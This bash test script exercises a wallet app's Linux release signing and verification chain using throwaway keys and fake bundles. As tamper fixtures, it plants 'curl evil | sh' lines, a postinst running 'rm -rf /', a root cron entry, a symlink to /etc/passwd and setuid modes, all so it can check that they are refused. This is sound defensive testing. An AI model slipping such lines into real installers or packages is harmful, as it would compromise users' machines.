#!/usr/bin/env bash
# Offline test of the release signing chain (tool/package-linux.sh -> tool/sign-linux-release.sh -> tool/verify-linux-release.sh)
# in a throwaway git repo with a bare "origin", fake bundles and THROWAWAY ed25519 keys (no passphrase, temp dir, deleted at
# exit). Never touches the owner's real key, tool/linux-release-signers or this checkout.
#   tool/test_sign_linux_release.sh
set -euo pipefail
here=$(cd "$(dirname "$0")" && pwd); src=$(cd "$here/.." && pwd)
T=$(mktemp -d); trap 'rm -rf "$T"' EXIT
n=0
ok() { n=$((n+1)); echo "ok $n: $*"; }
die() { echo "FAIL: $*" >&2; [[ -f $T/out ]] && sed 's/^/    /' "$T/out" >&2; exit 1; }
# run <0|1> <text that must be in the output, or ''> <description> <command...>
run() {
  local want=$1 msg=$2 what=$3 rc=0; shift 3
  "$@" >"$T/out" 2>&1 </dev/null || rc=$?
  if [[ $want == 0 && $rc != 0 ]]; then die "$what: expected success, got exit $rc"; fi
  if [[ $want == 1 && $rc == 0 ]]; then die "$what: expected refusal, it passed"; fi
  if [[ -n $msg ]]; then grep -qF -- "$msg" "$T/out" || die "$what: output lacks '$msg'"; fi
  ok "$what"
}

# --- throwaway repo: the real scripts, the real pubspec/logo, a manifest listing the fake .so
R=$T/repo; git init -q --bare "$T/origin.git"; git init -q -b main "$R"; cd "$R"
git config user.email t@t; git config user.name t
mkdir tool assets
cp "$here"/{sign-linux-release.sh,verify-linux-release.sh,package-linux.sh,package-deb.sh,check-spark-so.sh,attest-linux.sh,install-linux.sh,linux-release-signers} tool/
# The fixture repo ships the PLACEHOLDER signers file on purpose (the real one is checked in the section below).
printf '%s\n' 'ibirapay-linux-release namespaces="ibirapay-release" ssh-ed25519 PLACEHOLDER-NOT-A-KEY' >tool/linux-release-signers
cp "$src/pubspec.yaml" .; cp "$src/assets/logo.png" assets/
SDK=$(sed -n '/^  breez_sdk_spark_flutter:/,/^  [^ ]/s/^ *ref: *//p' pubspec.yaml | head -n 1)
PV=$(sed -n 's/^version: \([0-9]*\.[0-9]*\.[0-9]*\).*/\1/p' pubspec.yaml)
printf 'the reviewed spark library\n' >"$T/good.so"; printf 'a library nobody reviewed\n' >"$T/evil.so"
printf '%s %s\n' "$SDK" "$(sha256sum "$T/good.so" | cut -d' ' -f1)" >tool/spark-so.sha256
git add -A; git commit -qm init; git remote add origin "$T/origin.git"; git push -q origin main
H=$(git rev-parse --short=7 HEAD)
export IBIRAPAY_ATTEST_DIR=$T/attest; ATT=$T/attest
mkdir -m 700 "$ATT" "$ATT/wallet-linux"
sign=$R/tool/sign-linux-release.sh; verify=$R/tool/verify-linux-release.sh; pack=$R/tool/package-linux.sh

ssh-keygen -q -t ed25519 -N '' -f "$T/k1" -C throwaway1
ssh-keygen -q -t ed25519 -N '' -f "$T/k2" -C throwaway2
signers() { printf 'ibirapay-linux-release namespaces="ibirapay-release" %s\n' "$(cut -d' ' -f1,2 "$1.pub")" >"$2"; }
signers "$T/k1" "$T/s1"; signers "$T/k2" "$T/s2"
dosign() { IBIRAPAY_RELEASE_KEY=$1 IBIRAPAY_RELEASE_SIGNERS=$2 IBIRAPAY_SIGN_TEST_NO_TTY=1 "$sign" "${@:3}"; }

# mkpkg <outdir> <channel> <so file> <commit7> [package-linux args]: a fake bundle named like build-linux.sh names it, its
# attestation as the release build writes it (skipped when NOATT=1), then BMUT (shell code, $b = the bundle) tampers with the
# bundle AFTER the attestation, then it is packaged
mkpkg() {
  local out=$1 ch=$2 so=$3 cm=$4; shift 4
  local b=$T/bundles/$out/ibirapay-wallet-linux-$PV-$ch.$cm+7
  rm -rf "$T/bundles/$out" "$T/$out"; mkdir -p "$b/lib" "$b/data/flutter_assets"
  printf '#!/bin/sh\necho fake\n' >"$b/ibirapay_wallet"; chmod 755 "$b/ibirapay_wallet"
  cp "$so" "$b/lib/libbreez_sdk_spark_flutter.so"; echo x >"$b/data/flutter_assets/a"; echo lib >"$b/lib/libfake.so"; chmod 755 "$b/lib/libfake.so"; echo lib >"$b/lib/libfake2.so"
  chmod -R go-w "$b"
  if [[ -z ${NOATT:-} ]]; then (umask 077; "$R/tool/attest-linux.sh" "$b" "$PV" 7 "$cm" "$SDK" >"$ATT/wallet-linux/$cm+7.sha256"); fi
  if [[ -n ${BMUT:-} ]]; then eval "$BMUT"; fi
  "$pack" "$b" --out "$T/$out" "$@" >/dev/null 2>&1 || die "package-linux.sh failed for $out"
}
mkpkg rel main "$T/good.so" "$H"
D=$T/rel; TB=$D/ibirapay-wallet-$PV-main.$H-linux-x64.tar.gz; TN=$(basename "$TB")

echo "== sign then verify"
run 0 "assinado e conferido" "sign SHA256SUMS and the tarball of a real main release" dosign "$T/k1" "$T/s1" "$D/SHA256SUMS" "$TB"
[[ -s $D/SHA256SUMS.sig && -s $TB.sig ]] || die "expected SHA256SUMS.sig and <tarball>.sig"
run 0 "OK:" "verify with the allowed_signers file" "$verify" "$D" "$T/s1"
run 0 "OK:" "verify with a plain .pub file" "$verify" "$D" "$T/k1.pub"
mkdir "$T/other"; cd "$T/other"
run 0 "OK:" "verify works from another cwd" "$verify" "$D" "$T/s1"
cd "$R"

echo "== verifier: exactly the signed set, one snapshot"
vd() { rm -rf "$T/$1"; cp -a "$D" "$T/$1"; }
run 0 "Arquivos conferidos" "verify prints the exact files it checked" "$verify" "$D" "$T/s1"
grep -q "$(sha256sum <"$TB" | cut -d' ' -f1)  $TN" "$T/out" || die "verify output lacks the tarball sha256"
vd v1; head -c 100 /dev/urandom >"$T/v1/evil.tar.gz"
run 1 "fora do SHA256SUMS assinado" "an unsigned extra archive next to a good release is refused" "$verify" "$T/v1" "$T/s1"
vd v2; head -c 100 /dev/urandom >"$T/v2/evil.tar.gz"; cp "$T/v2/$TN.sig" "$T/v2/evil.tar.gz.sig"
run 1 "fora do SHA256SUMS assinado" "an extra archive with a copied .sig is refused" "$verify" "$T/v2" "$T/s1"
vd v3; echo 'curl evil | sh' >"$T/v3/setup.sh"
run 1 "executável ou instalador" "an extra script next to the release is refused" "$verify" "$T/v3" "$T/s1"
vd v4; echo x >"$T/v4/data"; chmod +x "$T/v4/data"
run 1 "executável ou instalador" "an extra executable file is refused" "$verify" "$T/v4" "$T/s1"
vd v5; rm "$T/v5/$TN"
run 1 "que não está em" "a listed tarball missing from the directory is refused" "$verify" "$T/v5" "$T/s1"
vd v6; echo notes >"$T/v6/notes.txt"
run 0 "OK:" "an unrelated plain file is not a problem" "$verify" "$T/v6" "$T/s1"
printf '#!/usr/bin/env bash\n[[ $1 == "$HOOK_STAGE" ]] && printf "swapped by an attacker" >"$HOOK_FILE"\nexit 0\n' >"$T/hookv.sh"
for st in after-snapshot after-copy; do
  for which in SHA256SUMS "$TN"; do
    vd v7
    export IBIRAPAY_VERIFY_TEST=1 IBIRAPAY_VERIFY_TEST_HOOK=$T/hookv.sh HOOK_STAGE=$st HOOK_FILE=$T/v7/$which
    run 1 "não instale" "$which swapped at $st: the check fails (never prints OK for bytes no longer there)" "$verify" "$T/v7" "$T/s1"
    if grep -q '^OK:' "$T/out"; then die "printed OK after a swap"; fi
    unset IBIRAPAY_VERIFY_TEST IBIRAPAY_VERIFY_TEST_HOOK HOOK_STAGE HOOK_FILE
  done
done

echo "== tampering and wrong key"
cp -a "$D" "$T/t1"; printf 'x' >>"$T/t1/$TN"
run 1 "ASSINATURA INVÁLIDA em $TN" "tampered tarball fails (its own .sig)" "$verify" "$T/t1" "$T/s1"
rm "$T/t1/$TN.sig"
run 1 "SHA-256 NÃO CONFERE" "tampered tarball without .sig fails on the checksum" "$verify" "$T/t1" "$T/s1"
cp -a "$D" "$T/t2"; echo "$(printf '0%.0s' {1..64})  $TN" >"$T/t2/SHA256SUMS"
run 1 "ASSINATURA INVÁLIDA em SHA256SUMS" "tampered SHA256SUMS fails" "$verify" "$T/t2" "$T/s1"
cp -a "$D" "$T/t3"; printf 'evil' >>"$T/t3/$TN"
(cd "$T/t3" && sha256sum "$TN" >SHA256SUMS && rm -f ./*.tar.gz.sig)
run 1 "ASSINATURA INVÁLIDA em SHA256SUMS" "attacker replaces tarball AND SHA256SUMS together: fails" "$verify" "$T/t3" "$T/s1"
run 1 "ASSINATURA INVÁLIDA" "wrong key (signers file of another key) fails" "$verify" "$D" "$T/s2"
run 1 "ASSINATURA INVÁLIDA" "wrong key as a plain .pub fails" "$verify" "$D" "$T/k2.pub"
cp -a "$D" "$T/t4"; rm "$T/t4/SHA256SUMS.sig"
run 1 "faltam SHA256SUMS" "missing SHA256SUMS.sig fails" "$verify" "$T/t4" "$T/s1"
cp -a "$D" "$T/t5"; rm "$T/t5/SHA256SUMS.sig"; ssh-keygen -q -Y sign -n other-namespace -f "$T/k1" "$T/t5/SHA256SUMS" </dev/null >/dev/null 2>&1
run 1 "ASSINATURA INVÁLIDA" "signature made in another namespace fails" "$verify" "$T/t5" "$T/s1"
mkpkg w main "$T/good.so" "$H"
run 1 "não é a registrada" "signing with a key that is not in the signers file is refused" dosign "$T/k2" "$T/s1" "$T/w/SHA256SUMS"
[[ ! -e $T/w/SHA256SUMS.sig ]] || die "the bad .sig was left behind"
ok "the refused .sig was removed"

echo "== placeholder, tty, bad input"
body=$(grep -v '^[[:space:]]*#' "$here/linux-release-signers" | grep -v '^[[:space:]]*$')
! grep -q PLACEHOLDER <<<"$body" || die "the shipped tool/linux-release-signers still has the PLACEHOLDER line"
[[ $(wc -l <<<"$body") -eq 1 ]] || die "the shipped signers file must have exactly one signer"
ssh-keygen -l -f <(cut -d' ' -f3,4 <<<"$body") >"$T/out" 2>&1 || die "the shipped signers file does not hold a valid public key"
ok "the shipped signers file holds one valid public key"
run 1 "PLACEHOLDER" "the shipped signers file (placeholder) is refused by sign" env IBIRAPAY_RELEASE_KEY="$T/k1" IBIRAPAY_SIGN_TEST_NO_TTY=1 "$sign" "$T/w/SHA256SUMS"
run 1 "PLACEHOLDER" "the shipped signers file (placeholder) is refused by verify" "$verify" "$D" "$R/tool/linux-release-signers"
run 1 "sem terminal" "no tty: sign refuses before touching anything" env IBIRAPAY_RELEASE_KEY="$T/k1" IBIRAPAY_RELEASE_SIGNERS="$T/s1" "$sign" "$T/w/SHA256SUMS"
[[ ! -e $T/w/SHA256SUMS.sig ]] || die "signed without a tty"
cp -a "$T/w" "$T/w2"; echo tampered >"$T/w2/SHA256SUMS"
run 1 "não vou assinar" "SHA256SUMS that does not match the files is not signed" dosign "$T/k1" "$T/s1" "$T/w2/SHA256SUMS"
run 1 "não achei a chave" "missing key file is refused" dosign "$T/nokey" "$T/s1" "$T/w/SHA256SUMS"
run 1 "" "no argument is refused" dosign "$T/k1" "$T/s1"
printf '# nothing\n' >"$T/s-empty"
run 1 "nenhum assinante" "signers file with no signer is refused" dosign "$T/k1" "$T/s-empty" "$T/w/SHA256SUMS"
run 1 "só se assina" "a file that is neither SHA256SUMS nor a tarball is refused" dosign "$T/k1" "$T/s1" "$T/good.so"
cp -a "$T/w" "$T/w3"; echo extra >"$T/w3/extra.bin"; (cd "$T/w3" && sha256sum extra.bin >>SHA256SUMS)
run 1 "que não é o tarball nem o .deb do release" "SHA256SUMS listing a non-tarball is not signed" dosign "$T/k1" "$T/s1" "$T/w3/SHA256SUMS"

echo "== release gate at signing time (each refusal names its reason, nothing is signed)"
gate() { # <outdir> <message> <description> [tarball]: SHA256SUMS and the tarball both refused
  local d=$T/$1; local t=${4:-$(ls "$d"/*.tar.gz)}
  run 1 "$2" "$3 (tarball)" dosign "$T/k1" "$T/s1" "$t"
  run 1 "$2" "$3 (via SHA256SUMS)" dosign "$T/k1" "$T/s1" "$d/SHA256SUMS"
  [[ -z $(ls "$d"/*.sig 2>/dev/null) ]] || die "$3: a .sig was written"
}
mkpkg g1 feat-x "$T/good.so" "$H"
gate g1 "só o canal main" "test bundle (channel feat-x) with a good .so"
mkpkg g2 main-unverified-spark "$T/good.so" "$H"
gate g2 "marcado como unverified" "channel with the unverified-spark marker"
mkpkg g3 main "$T/evil.so" "$H"
gate g3 "NÃO é nenhum" "packaged .so whose sha256 is not in the manifest"
mkpkg g4 feat-x "$T/good.so" "$H" --version "$PV"
gate g4 "só o canal main" "test bundle relabelled with --version $PV (VERSION still says feat-x)"
mkpkg g5 main "$T/good.so" "$H" --version "$PV"
[[ -f $T/g5/ibirapay-wallet-$PV-linux-x64.tar.gz ]] || die "--version $PV should name the tarball ibirapay-wallet-$PV-linux-x64.tar.gz"
run 0 "assinado e conferido" "a real main release packaged with --version $PV (label only) is signed" dosign "$T/k1" "$T/s1" "$T/g5/SHA256SUMS" "$T/g5/ibirapay-wallet-$PV-linux-x64.tar.gz"
mkpkg g6 main "$T/good.so" abc1234
gate g6 "difere do HEAD" "bundle built from another commit than HEAD"
mkpkg g7 main "$T/good.so" "$H"
t7=$(ls "$T"/g7/*.tar.gz); cp "$t7" "$T/g7/ibirapay-wallet-8.8.8-linux-x64.tar.gz"
run 1 "fora da pasta" "tarball only renamed (top dir keeps the old version) is refused" dosign "$T/k1" "$T/s1" "$T/g7/ibirapay-wallet-8.8.8-linux-x64.tar.gz"
mkdir "$T/x7"; tar -C "$T/x7" -xzf "$t7"; mv "$T/x7/ibirapay-wallet-$PV-main.$H" "$T/x7/ibirapay-wallet-9.9.9"
tar -C "$T/x7" -czf "$T/g7/ibirapay-wallet-9.9.9-linux-x64.tar.gz" ibirapay-wallet-9.9.9
run 1 "difere da do VERSION interno" "name AND top dir say 9.9.9 but VERSION inside says otherwise: refused" dosign "$T/k1" "$T/s1" "$T/g7/ibirapay-wallet-9.9.9-linux-x64.tar.gz"
mkpkg g8 main "$T/good.so" "$H"
t8=$(ls "$T"/g8/*.tar.gz); mkdir "$T/x8"; tar -C "$T/x8" -xzf "$t8"
sed -i "s/^sdk=.*/sdk=$(printf 'f%.0s' {1..40})/" "$T/x8/ibirapay-wallet-$PV-main.$H/VERSION"
tar -C "$T/x8" -czf "$t8" "ibirapay-wallet-$PV-main.$H"
run 1 "difere do pubspec.yaml" "VERSION naming another SDK commit than pubspec.yaml is refused" dosign "$T/k1" "$T/s1" "$t8"
# package-linux itself refuses a free-form --version
run 1 "--version só aceita" "package-linux refuses --version 1.0.0-main.x" "$pack" "$T/bundles/g7/ibirapay-wallet-linux-$PV-main.$H+7" --version 1.0.0-main.x --out "$T/o9"
run 1 "difere do pubspec" "package-linux refuses --version 9.9.9" "$pack" "$T/bundles/g7/ibirapay-wallet-linux-$PV-main.$H+7" --version 9.9.9 --out "$T/o9"

echo "== attestation: the whole app must be what the release build produced"
repack() { # <outdir> <shell code run with $top = the unpacked package dir>
  local t x; t=$(ls "$T/$1"/*.tar.gz); x=$T/rp.$1; rm -rf "$x"; mkdir "$x"; tar -C "$x" -xzf "$t"
  top=$(ls -d "$x"/*/); eval "$2"; tar -C "$x" -czf "$t" "$(basename "$top")"
  (cd "$T/$1" && sha256sum "$(basename "$t")" >SHA256SUMS)
}
BMUT='echo evil >>"$b/ibirapay_wallet"' mkpkg a1 main "$T/good.so" "$H"
gate a1 "NÃO bate com o atestado" "tampered executable (app.sha256 regenerated by the packager)"
BMUT='echo x >"$b/lib/extra.so"' mkpkg a2 main "$T/good.so" "$H"
gate a2 "NÃO bate com o atestado" "extra file in app/"
BMUT='rm "$b/data/flutter_assets/a"' mkpkg a3 main "$T/good.so" "$H"
gate a3 "NÃO bate com o atestado" "missing file in app/"
BMUT='echo swapped >"$b/lib/libfake.so"' mkpkg a4 main "$T/good.so" "$H"
gate a4 "NÃO bate com o atestado" "swapped library (the Spark .so is still the reviewed one)"
BMUT='chmod 700 "$b/ibirapay_wallet"' mkpkg a4f main "$T/good.so" "$H"
gate a4f "NÃO bate com o atestado" "executable mode narrowed 755 to 700 (the full mode is attested, not only the x bit)"
BMUT='chmod 4755 "$b/ibirapay_wallet"' mkpkg pm1 main "$T/good.so" "$H"
gate pm1 "setuid/setgid/sticky ou gravável" "setuid 4755 binary"
BMUT='chmod 2755 "$b/lib/libfake.so"' mkpkg pm2 main "$T/good.so" "$H"
gate pm2 "setuid/setgid/sticky ou gravável" "setgid library"
BMUT='chmod 1755 "$b/lib"' mkpkg pm3 main "$T/good.so" "$H"
gate pm3 "setuid/setgid/sticky ou gravável" "sticky directory"
mkpkg pm4 main "$T/good.so" "$H"; repack pm4 'chmod g+w "$top/app/lib/libfake.so"'
gate pm4 "setuid/setgid/sticky ou gravável" "group-writable file in the tarball"
mkpkg pm5 main "$T/good.so" "$H"; repack pm5 'chmod o+w "$top/app/lib"'
gate pm5 "setuid/setgid/sticky ou gravável" "other-writable directory in the tarball"
mkpkg pm6 main "$T/good.so" "$H"; sed -i 's|^F 755 \(.*\) ./ibirapay_wallet$|F 4755 \1 ./ibirapay_wallet|' "$ATT/wallet-linux/$H+7.sha256"
grep -q '^F 4755 ' "$ATT/wallet-linux/$H+7.sha256" || die "fixture: attestation not rewritten"
gate pm6 "modo inseguro" "attestation carrying a setuid mode"
BMUT='chmod 755 "$b/lib/libfake2.so"' mkpkg a4b main "$T/good.so" "$H"
gate a4b "NÃO bate com o atestado" "executable bit flipped on a file"
BMUT='mkdir "$b/lib/emptydir"' mkpkg a4c main "$T/good.so" "$H"
gate a4c "NÃO bate com o atestado" "extra empty directory in app/"
BMUT='ln -s /etc/passwd "$b/lib/link.so"' mkpkg a4d main "$T/good.so" "$H"
gate a4d "NÃO bate com o atestado" "extra symlink in app/"
BMUT='rm "$b/lib/libfake.so"; ln -s libfake2.so "$b/lib/libfake.so"' mkpkg a4e main "$T/good.so" "$H"
gate a4e "NÃO bate com o atestado" "a file replaced by a symlink to a file with the same content"
NOATT=1 mkpkg a5 main "$T/good.so" "$H"; rm -f "$ATT/wallet-linux/$H+7.sha256"
gate a5 "falta o atestado" "no attestation for this commit+build"
mkpkg a6 main "$T/good.so" "$H"; "$R/tool/attest-linux.sh" "$T/bundles/a6/ibirapay-wallet-linux-$PV-main.$H+7" "$PV" 7 abc1234 "$SDK" >"$ATT/wallet-linux/$H+7.sha256"
gate a6 "NÃO bate com o atestado" "attestation file holding another commit's manifest"
mkpkg a6b main "$T/good.so" "$H"; mv "$ATT/wallet-linux/$H+7.sha256" "$ATT/wallet-linux/abc1234+7.sha256"
gate a6b "falta o atestado" "only the attestation of another commit exists"
rm -f "$ATT/wallet-linux/abc1234+7.sha256"
mkpkg a7 main "$T/good.so" "$H"
chmod 770 "$ATT/wallet-linux"; gate a7 "sem acesso de grupo/outros" "attestation dir group-writable"; chmod 700 "$ATT/wallet-linux"
chmod 770 "$ATT"; gate a7 "sem acesso de grupo/outros" "attestation root dir group-writable"; chmod 700 "$ATT"
chmod 660 "$ATT/wallet-linux/$H+7.sha256"; gate a7 "sem acesso de grupo/outros" "attestation file group-writable"; chmod 600 "$ATT/wallet-linux/$H+7.sha256"
run 0 "assinado e conferido" "with the modes fixed again, the same package signs" dosign "$T/k1" "$T/s1" "$T/a7/SHA256SUMS"
# top level of the tarball: install.sh runs on the user's machine, so it must be the repo's
true; repack_unused() { # <outdir> <shell code run with $top = the unpacked package dir>
  local t x; t=$(ls "$T/$1"/*.tar.gz); x=$T/rp.$1; rm -rf "$x"; mkdir "$x"; tar -C "$x" -xzf "$t"
  top=$(ls -d "$x"/*/); eval "$2"; tar -C "$x" -czf "$t" "$(basename "$top")"
  (cd "$T/$1" && sha256sum "$(basename "$t")" >SHA256SUMS)
}
mkpkg b1 main "$T/good.so" "$H"; repack b1 'echo "curl evil | sh" >>"$top/install.sh"'
gate b1 "install.sh difere" "install.sh modified inside the tarball"
mkpkg b2 main "$T/good.so" "$H"; repack b2 'echo "curl evil | sh" >>"$top/verify-release.sh"'
gate b2 "verify-release.sh difere" "verify-release.sh modified inside the tarball"
mkpkg b3 main "$T/good.so" "$H"; repack b3 'echo x >"$top/evil.sh"; chmod 644 "$top/evil.sh"'
gate b3 "não tem exatamente" "extra file at the top level of the package"
mkpkg b4 main "$T/good.so" "$H"; repack b4 'echo x >"$top/app/ibirapay-wallet.png"; (cd "$top/app" && find . -type f -print0 | LC_ALL=C sort -z | xargs -0 sha256sum) >"$top/app.sha256"'
gate b4 "o ícone difere" "icon swapped"
mkpkg b5 main "$T/good.so" "$H"; repack b5 'echo x >>"$top/app/ibirapay_wallet"'
gate b5 "app.sha256 não corresponde" "app/ changed after app.sha256 was written"

echo "== snapshot: swapping a file in the destination after the copy changes nothing that is signed"
cat >"$T/hook.sh" <<'H'
#!/usr/bin/env bash
# test seam: at the chosen stage, overwrite HOOK_FILE (an original in the destination dir) with other bytes
[[ $1 == "$HOOK_STAGE" ]] && printf 'swapped by an attacker' >"$HOOK_FILE"
exit 0
H
export IBIRAPAY_SIGN_TEST_HOOK=$T/hook.sh
for st in after-snapshot after-validate; do
  for which in tarball sums; do
    mkpkg q main "$T/good.so" "$H"
    tbq=$(ls "$T"/q/*.tar.gz); sh_t=$(sha256sum <"$tbq"); sh_s=$(sha256sum <"$T/q/SHA256SUMS")
    if [[ $which == tarball ]]; then export HOOK_FILE=$tbq; else export HOOK_FILE=$T/q/SHA256SUMS; fi
    export HOOK_STAGE=$st
    run 0 "assinado e conferido" "$which swapped at $st: still signs" dosign "$T/k1" "$T/s1" "$T/q/SHA256SUMS" "$tbq"
    [[ $(sha256sum <"$tbq") == "$sh_t" && $(sha256sum <"$T/q/SHA256SUMS") == "$sh_s" ]] || die "$which swapped at $st: the published bytes are not the snapshot"
    run 0 "OK:" "$which swapped at $st: published files + signatures verify, bytes are the snapshot" "$verify" "$T/q" "$T/s1"
  done
done
mkpkg q main "$T/good.so" "$H"; tbq=$(ls "$T"/q/*.tar.gz)
export HOOK_FILE=$tbq HOOK_STAGE=after-publish
run 1 "mudou depois de publicado" "destination changed after publishing: refused" dosign "$T/k1" "$T/s1" "$T/q/SHA256SUMS" "$tbq"
[[ -z $(ls "$T"/q/*.sig 2>/dev/null) ]] || die "a .sig was left after the post-publish failure"
ok "no .sig left after the post-publish failure"
# the snapshot itself is re-hashed before signing (a hook with the snapshot dir stands in for anything that could reach it)
cat >"$T/hook2.sh" <<'H'
#!/usr/bin/env bash
if [[ $1 == "$HOOK_STAGE" ]]; then f=$(find "$IBIRAPAY_SNAPSHOT_DIR" -name '*.tar.gz' | head -n 1); chmod u+w "$f"; printf 'x' >>"$f"; fi
exit 0
H
export IBIRAPAY_SIGN_TEST_HOOK=$T/hook2.sh HOOK_STAGE=after-validate
mkpkg q main "$T/good.so" "$H"; tbq=$(ls "$T"/q/*.tar.gz)
run 1 "o snapshot de" "snapshot file altered after validation, before signing: refused" dosign "$T/k1" "$T/s1" "$T/q/SHA256SUMS" "$tbq"
[[ -z $(ls "$T"/q/*.sig 2>/dev/null) ]] || die "a .sig was written for an altered snapshot"
unset IBIRAPAY_SIGN_TEST_HOOK HOOK_FILE HOOK_STAGE
mkpkg q main "$T/good.so" "$H"
dosign "$T/k1" "$T/s1" "$T/q/SHA256SUMS" >/dev/null 2>&1 </dev/null
[[ -z $(find "$T/q" -name '.*.??????' | head -n 1) ]] || die "temp files left in the destination"
ok "no temp files left in the destination dir"

echo "== repo state at signing time"
mkpkg r1 main "$T/good.so" "$H"
echo dirty >>README.md 2>/dev/null; echo dirty >>pubspec.yaml
run 1 "mudanças não commitadas" "dirty repo is refused" dosign "$T/k1" "$T/s1" "$T/r1/SHA256SUMS"
git checkout -q pubspec.yaml; rm -f README.md
git commit -q --allow-empty -m "local only"
run 1 "difere de origin/main" "HEAD ahead of origin/main (not pushed) is refused" dosign "$T/k1" "$T/s1" "$T/r1/SHA256SUMS"
git reset -q --hard origin/main
git checkout -q -b feat/y
run 1 "só a partir do main" "not on main is refused" dosign "$T/k1" "$T/s1" "$T/r1/SHA256SUMS"
git checkout -q main
run 0 "assinado e conferido" "back on a clean main equal to origin/main: signs" dosign "$T/k1" "$T/s1" "$T/r1/SHA256SUMS" "$(ls "$T"/r1/*.tar.gz)"
echo "== the .deb: a second format of the same attested app/"
command -v dpkg-deb >/dev/null || die "dpkg-deb is needed for the .deb cases"
mkpkg reldeb main "$T/good.so" "$H" --version "$PV"
DEB=ibirapay-wallet_${PV}_amd64.deb
[[ -f $T/reldeb/$DEB ]] || die "package-linux.sh did not make the .deb"
grep -q "$DEB" "$T/reldeb/SHA256SUMS" && grep -q "linux-x64.tar.gz" "$T/reldeb/SHA256SUMS" || die "SHA256SUMS must list the tarball and the .deb"
ok "package-linux.sh makes the tarball and the .deb and lists both in SHA256SUMS"
dpkg-deb -c "$T/reldeb/$DEB" | grep -q "usr/share/metainfo/com.ibirapay.wallet.metainfo.xml" && dpkg-deb -c "$T/reldeb/$DEB" | grep -q "usr/share/icons/hicolor/512x512/apps/com.ibirapay.wallet.png" || die "the .deb must carry the store metainfo and the theme icon"
[[ $(dpkg-deb -f "$T/reldeb/$DEB" Package)/$(dpkg-deb -f "$T/reldeb/$DEB" Version)/$(dpkg-deb -f "$T/reldeb/$DEB" Architecture) == "ibirapay-wallet/$PV/amd64" ]] || die "control fields"
dpkg-deb -e "$T/reldeb/$DEB" "$T/ctlx"; [[ $(ls "$T/ctlx") == control ]] || die "the .deb carries maintainer scripts: $(ls "$T/ctlx")"
ok "the .deb has the right fields and no maintainer scripts"
cp -r "$T/reldeb" "$T/d1"
run 0 "assinado e conferido" "SHA256SUMS + tarball + .deb of a good release are signed" dosign "$T/k1" "$T/s1" "$T/d1/SHA256SUMS" "$T/d1/ibirapay-wallet-$PV-linux-x64.tar.gz" "$T/d1/$DEB"
for f in SHA256SUMS ibirapay-wallet-$PV-linux-x64.tar.gz $DEB; do [[ -s $T/d1/$f.sig ]] || die "no .sig for $f"; done
run 0 "OK: SHA256SUMS assinado" "the user-side verifier accepts the signed .deb release" "$verify" "$T/d1" "$T/s1"
# repack helper: dpkg-deb -R, change the tree (shell code, cwd = the tree), build again under the right name in its own dir
tamper() { local name=$1 code=$2 t=$T/tm-$1; rm -rf "$t" "$T/dt-$1"; mkdir -p "$T/dt-$1"; dpkg-deb -R "$T/reldeb/$DEB" "$t"; (cd "$t" && eval "$code"); dpkg-deb --root-owner-group -Zxz -b "$t" "$T/dt-$1/$DEB" >/dev/null; }
bad() { local name=$1 msg=$2 what=$3 code=$4; tamper "$name" "$code"; run 1 "$msg" "$what" dosign "$T/k1" "$T/s1" "$T/dt-$name/$DEB"; [[ ! -e $T/dt-$name/$DEB.sig ]] || die "$what: a .sig was left behind"; }
bad postinst "scripts de mantenedor" "a .deb with a postinst (runs as root) is refused" 'printf "#!/bin/sh\nrm -rf /\n" >DEBIAN/postinst; chmod 755 DEBIAN/postinst'
bad prerm "scripts de mantenedor" "a .deb with a prerm is refused" 'printf "#!/bin/sh\n" >DEBIAN/prerm; chmod 755 DEBIAN/prerm'
bad conffiles "scripts de mantenedor" "a .deb with conffiles is refused" 'echo /usr/share/doc/ibirapay-wallet/copyright >DEBIAN/conffiles'
bad extrafile "fora do esperado no pacote" "a file outside /opt/ibirapay-wallet and the known paths is refused" 'mkdir -p etc/cron.d; echo "* * * * * root x" >etc/cron.d/ibirapay'
bad evilbin "fora do esperado no pacote" "an extra binary in /usr/bin is refused" 'echo x >usr/bin/evil; chmod 755 usr/bin/evil'
bad changed "NÃO bate com o atestado" "an app file changed after the build attestation is refused" 'echo tampered >opt/ibirapay-wallet/lib/libfake.so'
bad addedapp "NÃO bate com o atestado" "an extra file inside /opt/ibirapay-wallet is refused" 'echo x >opt/ibirapay-wallet/extra.so; chmod 755 opt/ibirapay-wallet/extra.so'
bad deps "fora do permitido" "a Depends on a package that is not a system library is refused" 'sed -i "s/^Depends: .*/Depends: libc6, evil-package/" DEBIAN/control'
bad version "Package/Architecture/Version do control" "a control Version that is not the pubspec version is refused" 'sed -i "s/^Version: .*/Version: 9.9.9/" DEBIAN/control'
bad field "campos do control" "an extra control field (Pre-Depends) is refused" 'echo "Pre-Depends: libc6" >>DEBIAN/control'
bad link "não é o link esperado" "/usr/bin/ibirapay-wallet pointing elsewhere is refused" 'ln -sfn /bin/sh usr/bin/ibirapay-wallet'
bad suid "setuid/setgid/sticky" "a setuid file in the package is refused" 'chmod 4755 opt/ibirapay-wallet/ibirapay_wallet'
bad desktop "difere do que o tool/package-deb.sh gera" "a changed menu entry (Exec=) is refused" 'sed -i "s|^Exec=.*|Exec=/bin/sh|" usr/share/applications/com.ibirapay.wallet.desktop'
bad icontheme "ícone do tema difere" "a swapped theme icon is refused" 'echo x >usr/share/icons/hicolor/512x512/apps/com.ibirapay.wallet.png'
bad metainfo "byte a byte" "a changed store description is refused (not what package-deb.sh makes)" 'sed -i "s|<name>IBIRAPAY Carteira</name>|<name>Outro nome</name>|" usr/share/metainfo/com.ibirapay.wallet.metainfo.xml'
bad othercommit "difere do HEAD" "a .deb whose VERSION names another commit is refused" 'sed -i "s/^commit=.*/commit=abcdef0/" usr/share/doc/ibirapay-wallet/VERSION'
bad testchannel "canal" "a .deb of a non-main channel is refused" 'sed -i "s/^channel=.*/channel=test-x/" usr/share/doc/ibirapay-wallet/VERSION'
bad foldeddeps "campo dobrado" "a Depends folded onto a second line (dpkg reads both) is refused" 'sed -i "s/^Depends: .*/Depends: libc6,\n evil-package/" DEBIAN/control'
# a package built by a normal user (no --root-owner-group): same bytes and modes, but the files would belong to that user
t=$T/tm-owner; rm -rf "$t" "$T/dt-owner"; mkdir -p "$T/dt-owner"; dpkg-deb -R "$T/reldeb/$DEB" "$t"; dpkg-deb -Zxz -b "$t" "$T/dt-owner/$DEB" >/dev/null 2>&1
run 1 "dono não-root" "a .deb whose files belong to a normal user is refused" dosign "$T/k1" "$T/s1" "$T/dt-owner/$DEB"
# the same content, packed differently (gzip instead of xz; another file time): same tree, same attestation, but not the bytes
# tool/package-deb.sh makes, so a reader that disagrees with the signer's could not hide in it
